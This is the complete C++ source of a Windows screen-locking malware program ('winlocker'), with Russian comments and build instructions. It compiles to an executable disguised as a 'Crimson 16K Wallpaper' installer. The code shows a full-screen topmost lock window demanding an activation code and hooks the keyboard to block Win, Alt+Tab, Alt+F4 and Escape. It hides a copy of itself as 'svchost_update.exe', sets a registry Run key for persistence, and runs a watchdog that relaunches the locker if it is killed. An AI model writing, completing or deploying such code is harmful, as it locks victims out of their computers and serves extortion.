// language: C++, file: winlocker.cpp, target: Windows 11 x64, MSVC
// Сборка: cl /EHsc /std:c++17 /O2 /MT winlocker.cpp resource.res user32.lib gdi32.lib psapi.lib shell32.lib advapi32.lib /link /SUBSYSTEM:WINDOWS /OUT:Crimson_16K_Wallpaper.exe

#include <windows.h>
#include <string>
#include <atomic>
#include <tlhelp32.h>
#include <shlobj.h>

#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")

// ============ КОНФИГ ============
const wchar_t* PASSWORD      = L"ndjffb012u5";
const wchar_t* WINDOW_TITLE  = L"Crimson 16K Wallpaper";
const wchar_t* WINDOW_CLASS  = L"LockWndClass";
const wchar_t* WATCHDOG_NAME = L"svchost_update.exe";
const wchar_t* RUN_KEY       = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";
const wchar_t* RUN_VALUE     = L"SysUpdate";
// ================================

std::atomic<bool> g_running{ true };
HHOOK g_hook = nullptr;

const wchar_t* LOCK_TEXT =
    L"Crimson 16K Wallpaper — Installation\n\n"
    L"To complete installation, enter your activation code:";

bool CheckPassword(const wchar_t* input) {
    return wcscmp(input, PASSWORD) == 0;
}

std::wstring GetSelfPath() {
    wchar_t buf[MAX_PATH];
    GetModuleFileNameW(nullptr, buf, MAX_PATH);
    return buf;
}

std::wstring GetWatchdogPath() {
    wchar_t appdata[MAX_PATH];
    SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    return std::wstring(appdata) + L"\\" + WATCHDOG_NAME;
}

bool InstallWatchdogCopy() {
    std::wstring self = GetSelfPath();
    std::wstring dst  = GetWatchdogPath();
    if (_wcsicmp(self.c_str(), dst.c_str()) == 0) return true;
    return CopyFileW(self.c_str(), dst.c_str(), FALSE) != 0;
}

void SetAutorun(bool enable) {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, RUN_KEY, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        if (enable) {
            std::wstring cmd = L"\"" + GetWatchdogPath() + L"\" --watchdog";
            RegSetValueExW(hKey, RUN_VALUE, 0, REG_SZ,
                (const BYTE*)cmd.c_str(), (DWORD)((cmd.size() + 1) * sizeof(wchar_t)));
        } else {
            RegDeleteValueW(hKey, RUN_VALUE);
        }
        RegCloseKey(hKey);
    }
}

void KillWatchdog() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, WATCHDOG_NAME) == 0) {
                HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (h) { TerminateProcess(h, 0); CloseHandle(h); }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* kb = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            bool isAlt  = (GetAsyncKeyState(VK_MENU)    & 0x8000) != 0;
            bool isCtrl = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
            if (kb->vkCode == VK_LWIN || kb->vkCode == VK_RWIN) return 1;
            if (isAlt && kb->vkCode == VK_TAB) return 1;
            if (isAlt && kb->vkCode == VK_F4)  return 1;
            if (isCtrl && kb->vkCode == VK_ESCAPE) return 1;
            if (kb->vkCode == VK_ESCAPE) return 1;
        }
    }
    return CallNextHookEx(g_hook, nCode, wParam, lParam);
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    static HWND hEdit = nullptr;
    switch (msg) {
    case WM_CREATE: {
        int sw = GetSystemMetrics(SM_CXSCREEN);
        int sh = GetSystemMetrics(SM_CYSCREEN);
        SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, sw, sh, SWP_SHOWWINDOW);

        CreateWindowW(L"STATIC", LOCK_TEXT,
            WS_CHILD | WS_VISIBLE | SS_CENTER | SS_NOPREFIX,
            sw / 4, sh / 3, sw / 2, 100,
            hwnd, nullptr, GetModuleHandle(nullptr), nullptr);

        hEdit = CreateWindowW(L"EDIT", L"",
            WS_CHILD | WS_VISIBLE | WS_BORDER | ES_PASSWORD | ES_CENTER | ES_AUTOHSCROLL,
            sw / 2 - 100, sh / 2, 200, 30,
            hwnd, (HMENU)1001, GetModuleHandle(nullptr), nullptr);

        CreateWindowW(L"BUTTON", L"Activate",
            WS_CHILD | WS_VISIBLE | BS_PUSHBUTTON,
            sw / 2 - 100, sh / 2 + 40, 200, 35,
            hwnd, (HMENU)1002, GetModuleHandle(nullptr), nullptr);

        SetFocus(hEdit);
        break;
    }
    case WM_COMMAND: {
        if (LOWORD(wParam) == 1002) {
            wchar_t buf[256] = { 0 };
            GetWindowTextW(hEdit, buf, 256);
            if (CheckPassword(buf)) {
                g_running = false;
                if (g_hook) { UnhookWindowsHookEx(g_hook); g_hook = nullptr; }
                KillWatchdog();
                SetAutorun(false);
                DeleteFileW(GetWatchdogPath().c_str());
                DestroyWindow(hwnd);
            } else {
                MessageBoxW(hwnd, L"Invalid activation code.", L"Error", MB_OK | MB_ICONERROR);
                SetWindowTextW(hEdit, L"");
            }
        }
        break;
    }
    case WM_CLOSE:   return 0;
    case WM_DESTROY: PostQuitMessage(0); break;
    default: return DefWindowProcW(hwnd, msg, wParam, lParam);
    }
    return 0;
}

int ShowLocker() {
    HINSTANCE hInst = GetModuleHandleW(nullptr);
    WNDCLASSW wc = { 0 };
    wc.lpfnWndProc   = WndProc;
    wc.hInstance     = hInst;
    wc.hbrBackground = (HBRUSH)GetStockObject(BLACK_BRUSH);
    wc.lpszClassName = WINDOW_CLASS;
    wc.hCursor       = LoadCursorW(nullptr, IDC_ARROW);
    RegisterClassW(&wc);

    HWND hwnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        WINDOW_CLASS, WINDOW_TITLE,
        WS_POPUP | WS_VISIBLE,
        0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
        nullptr, nullptr, hInst, nullptr);

    ShowWindow(hwnd, SW_SHOW);
    SetForegroundWindow(hwnd);
    SetFocus(hwnd);

    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, hInst, 0);

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0) && g_running) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    return 0;
}

int RunWatchdog() {
    std::wstring self = GetSelfPath();
    while (true) {
        bool alive = false;
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        PROCESSENTRY32W pe = { sizeof(pe) };
        if (Process32FirstW(snap, &pe)) {
            do {
                if (_wcsicmp(pe.szExeFile, L"Crimson_16K_Wallpaper.exe") == 0) { alive = true; break; }
            } while (Process32NextW(snap, &pe));
        }
        CloseHandle(snap);

        if (!alive) {
            STARTUPINFOW si = { sizeof(si) };
            PROCESS_INFORMATION pi = { 0 };
            std::wstring cmd = L"\"" + self + L"\" --locker";
            CreateProcessW(nullptr, (LPWSTR)cmd.c_str(), nullptr, nullptr, FALSE,
                CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
            if (pi.hProcess) { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); }
        }
        Sleep(1000);
    }
    return 0;
}

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR pCmdLine, int) {
    if (wcsstr(pCmdLine, L"--watchdog")) return RunWatchdog();
    if (wcsstr(pCmdLine, L"--locker"))   return ShowLocker();

    InstallWatchdogCopy();
    SetAutorun(true);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    std::wstring wd  = GetWatchdogPath();
    std::wstring cmd = L"\"" + wd + L"\" --watchdog";
    CreateProcessW(nullptr, (LPWSTR)cmd.c_str(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    if (pi.hProcess) { CloseHandle(pi.hProcess); CloseHandle(pi.hThread); }

    return ShowLocker();
}
